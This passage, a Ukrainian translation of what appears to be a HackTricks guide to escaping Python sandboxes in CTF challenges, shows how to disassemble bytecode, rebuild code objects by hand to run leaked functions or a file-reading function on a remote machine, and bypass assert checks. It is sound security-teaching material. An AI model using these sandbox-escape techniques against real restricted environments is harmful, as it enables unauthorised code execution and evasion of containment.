Зверніть увагу: **якщо в пісочниці Python не вдається імпортувати `dis`** , можна отримати **байткод** функції (`get_flag.func_code.co_code`) і **дизасемблювати** його локально. Ви не побачите значення завантажуваних змінних (`LOAD_CONST`), але можете здогадатися про них за допомогою (`get_flag.func_code.co_consts`), оскільки `LOAD_CONST` також вказує зсув завантажуваної змінної.

```python
dis.dis('d\x01\x00}\x01\x00d\x02\x00}\x02\x00d\x03\x00d\x04\x00g\x02\x00}\x03\x00|\x00\x00|\x02\x00k\x02\x00r(\x00d\x05\x00Sd\x06\x00Sd\x00\x00S')
          0 LOAD_CONST          1 (1)
          3 STORE_FAST          1 (1)
          6 LOAD_CONST          2 (2)
          9 STORE_FAST          2 (2)
         12 LOAD_CONST          3 (3)
         15 LOAD_CONST          4 (4)
         18 BUILD_LIST          2
         21 STORE_FAST          3 (3)
         24 LOAD_FAST           0 (0)
         27 LOAD_FAST           2 (2)
         30 COMPARE_OP          2 (==)
         33 POP_JUMP_IF_FALSE    40
         36 LOAD_CONST          5 (5)
         39 RETURN_VALUE
    >>   40 LOAD_CONST          6 (6)
         43 RETURN_VALUE
         44 LOAD_CONST          0 (0)
         47 RETURN_VALUE
```

## <span class="translation-source-anchor" id="compiling-python"></span>Компіляція Python

А тепер уявімо, що вам якось вдалося **отримати дамп відомостей про функцію, яку ви не можете виконати** , але її **потрібно** **виконати** .\
Як у наведеному нижче прикладі: ви **маєте доступ до об’єкта коду** цієї функції, але, просто прочитавши дизасембльований код, **не зрозумієте, як обчислити прапорець** (_уявіть складнішу функцію `calc_flag`_).<sup>[[3]](#references)</sup>

```python
def get_flag(some_input):
    var1=1
    var2="secretcode"
    var3=["some","array"]
    def calc_flag(flag_rot2):
        return ''.join(chr(ord(c)-2) for c in flag_rot2)
    if some_input == var2:
        return calc_flag("VjkuKuVjgHnci")
    else:
        return "Nope"
```

### <span class="translation-source-anchor" id="creating-the-code-object"></span>Створення об’єкта коду

Перш за все, потрібно знати, **як створити й виконати об’єкт коду** , щоб створити такий об’єкт для виконання витоку нашої функції:

```python
code_type = type((lambda: None).__code__)
# Check the following hint if you get an error in calling this
code_obj = code_type(co_argcount, co_kwonlyargcount,
               co_nlocals, co_stacksize, co_flags,
               co_code, co_consts, co_names,
               co_varnames, co_filename, co_name,
               co_firstlineno, co_lnotab, freevars=None,
               cellvars=None)

# Execution
eval(code_obj) #Execute as a whole script

# If you have the code of a function, execute it
mydict = {}
mydict['__builtins__'] = __builtins__
function_type(code_obj, mydict, None, None, None)("secretcode")
```

> [!TIP]
> Залежно від версії Python, **параметри** `code_type` можуть мати **інший порядок**. Найкращий спосіб дізнатися порядок параметрів у вашій версії Python — виконати:
>
> ```
> import types
> types.CodeType.__doc__
> 'code(argcount, posonlyargcount, kwonlyargcount, nlocals, stacksize,\n      flags, codestring, constants, names, varnames, filename, name,\n      firstlineno, lnotab[, freevars[, cellvars]])\n\nCreate a code object.  Not for the faint of heart.'
> ```

### <span class="translation-source-anchor" id="recreating-a-leaked-function"></span>Відтворення функції, що витекла

> [!WARNING]
> У наступному прикладі ми візьмемо всі дані, необхідні для відтворення функції, безпосередньо з об’єкта коду цієї функції. У **реальному прикладі** всі **значення** , необхідні для виконання функції **`code_type`** , — це те, що **вам потрібно витягти**.

```python
fc = get_flag.__code__
# In a real situation the values like fc.co_argcount are the ones you need to leak
code_obj = code_type(fc.co_argcount, fc.co_kwonlyargcount, fc.co_nlocals, fc.co_stacksize, fc.co_flags, fc.co_code, fc.co_consts, fc.co_names, fc.co_varnames, fc.co_filename, fc.co_name, fc.co_firstlineno, fc.co_lnotab, cellvars=fc.co_cellvars, freevars=fc.co_freevars)

mydict = {}
mydict['__builtins__'] = __builtins__
function_type(code_obj, mydict, None, None, None)("secretcode")
#ThisIsTheFlag
```

### <span class="translation-source-anchor" id="bypass-defenses"></span>Обхід захисту

У попередніх прикладах на початку цієї публікації ви можете побачити, **як виконати будь-який код Python за допомогою функції `compile`**. Це цікаво, адже так можна **виконувати цілі скрипти** з циклами й усім іншим в **одному рядку** (і так само можна зробити за допомогою **`exec`**).\
Так чи інакше, іноді може бути корисно **створити** **скомпільований об'єкт** на локальній машині й виконати його на **машині CTF** (наприклад, тому що у нас немає функції `compiled` у CTF).

Наприклад, скомпілюємо й вручну виконаємо функцію, яка читає _./poc.py_:

```python
#Locally
def read():
    return open("./poc.py",'r').read()

read.__code__.co_code
't\x00\x00d\x01\x00d\x02\x00\x83\x02\x00j\x01\x00\x83\x00\x00S'
```

```python
#On Remote
function_type = type(lambda: None)
code_type = type((lambda: None).__code__) #Get <type 'type'>
consts = (None, "./poc.py", 'r')
bytecode = 't\x00\x00d\x01\x00d\x02\x00\x83\x02\x00j\x01\x00\x83\x00\x00S'
names = ('open','read')

# And execute it using eval/exec
eval(code_type(0, 0, 3, 64, bytecode, consts, names, (), 'noname', '<module>', 1, '', (), ()))

#You could also execute it directly
mydict = {}
mydict['__builtins__'] = __builtins__
codeobj = code_type(0, 0, 3, 64, bytecode, consts, names, (), 'noname', '<module>', 1, '', (), ())
function_type(codeobj, mydict, None, None, None)()
```

Якщо ви не можете отримати доступ до `eval` або `exec`, можна створити **належну функцію**, але її прямий виклик зазвичай завершиться помилкою: _конструктор недоступний в обмеженому режимі_. Тож вам потрібна **функція поза обмеженим середовищем, щоб викликати цю функцію.**

```python
#Compile a regular print
ftype = type(lambda: None)
ctype = type((lambda: None).func_code)
f = ftype(ctype(1, 1, 1, 67, '|\x00\x00GHd\x00\x00S', (None,), (), ('s',), 'stdin', 'f', 1, ''), {})
f(42)
```

## <span class="translation-source-anchor" id="decompiling-compiled-python"></span>Декомпіляція скомпільованого Python-коду

За допомогою таких інструментів, як [**https://www.decompiler.com/**](https://www.decompiler.com), можна **декомпілювати** заданий скомпільований код Python.

**Перегляньте цей посібник**:


{{#ref}}
../../basic-forensic-methodology/specific-software-file-type-tricks/.pyc.md
{{#endref}}

## <span class="translation-source-anchor" id="misc-python"></span>Різне про Python

### <span class="translation-source-anchor" id="assert"></span>Перевірити твердження

Під час виконання Python з оптимізаціями, увімкненими параметром `-O`, твердження assert і будь-який код, умова виконання якого залежить від значення **debug**, видаляються.\
Тому такі перевірки:<sup>[[6]](#references)</sup>

```python
def check_permission(super_user):
    try:
        assert(super_user)
        print("\nYou are a super user\n")
    except AssertionError:
        print(f"\nNot a Super User!!!\n")
```

будуть обійдені

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Pyjail](https://lbarman.ch/blog/pyjail/)
- [2] [Обхід пісочниці Python — CTF Wiki](https://ctf-wiki.github.io/ctf-wiki/pwn/linux/sandbox/python-sandbox-escape/)
- [3] [Вихід із пісочниці Python (звіт про кваліфікаційний етап NdH 2013)](https://blog.delroth.net/2013/03/escaping-a-python-sandbox-ndh-2013-quals-writeup/)
- [4] [Обхід «пісочниці» Python](https://gynvael.coldwind.pl/n/python_sandbox_escape)
- [5] [Eval справді небезпечний](https://nedbatchelder.com/blog/201206/eval_really_is_dangerous.html)
- [6] [Як твердження assert можуть призвести до зламу](https://infosecwriteups.com/how-assertions-can-get-you-hacked-da22c84fb8f6)
- [7] [CVE-2023-33733 (віддалене виконання коду через обчислення виразів у ReportLab rl_safe_eval) — NVD](https://nvd.nist.gov/vuln/detail/cve-2023-33733)
- [8] [c53elyas/CVE-2023-33733 PoC і звіт](https://github.com/c53elyas/CVE-2023-33733)
- [9] [0xdf: University (HTB) — використання вразливості xhtml2pdf/ReportLab CVE-2023-33733 для отримання віддаленого виконання коду](https://0xdf.gitlab.io/2025/08/09/htb-university.html)
- [10] [0xdf: HTB Interpreter — віддалене виконання коду через Mirth Connect XStream, злам хешів Mirth і підвищення привілеїв через обчислення f-рядка Flask](https://0xdf.gitlab.io/2026/05/30/htb-interpreter.html)
- [11] [SECCON CTF 2022 Quals: авторські розв’язання (англійською)](https://blog.arkark.dev/2022/11/18/seccon-en/#misc-latexipy)
- [12] [Анатомія RCE у LLM — блог досліджень загроз CyberArk](https://www.cyberark.com/resources/threat-research-blog/anatomy-of-an-llm-rce)
- [13] [BuckeyeCTF 2024: авторські розв’язання](https://corgi.rip/posts/buckeye-writeups/)
- [14] [GeeksforGeeks — вразливість у str.format() у Python](https://www.geeksforgeeks.org/vulnerability-in-str-format-in-python/)
- [15] [ur4ndom — GCTF 2022 Treebox](https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/)
- [16] [checkoway.net — роздуми — Pickle](https://checkoway.net/musings/pickle)
- [17] [Злам пісочниці AWS MCP для Python](https://xplo1t-sec.github.io/posts/breaking-the-aws-mcp-python-sandbox/)
- [18] [PEP 634 — структурне зіставлення з шаблоном: специфікація](https://peps.python.org/pep-0634/#class-patterns)
- [19] [Документація Python — вбудовані функції: `eval()` і `str()`](https://docs.python.org/3/library/functions.html)

{{#include ../../../banners/hacktricks-training.md}}
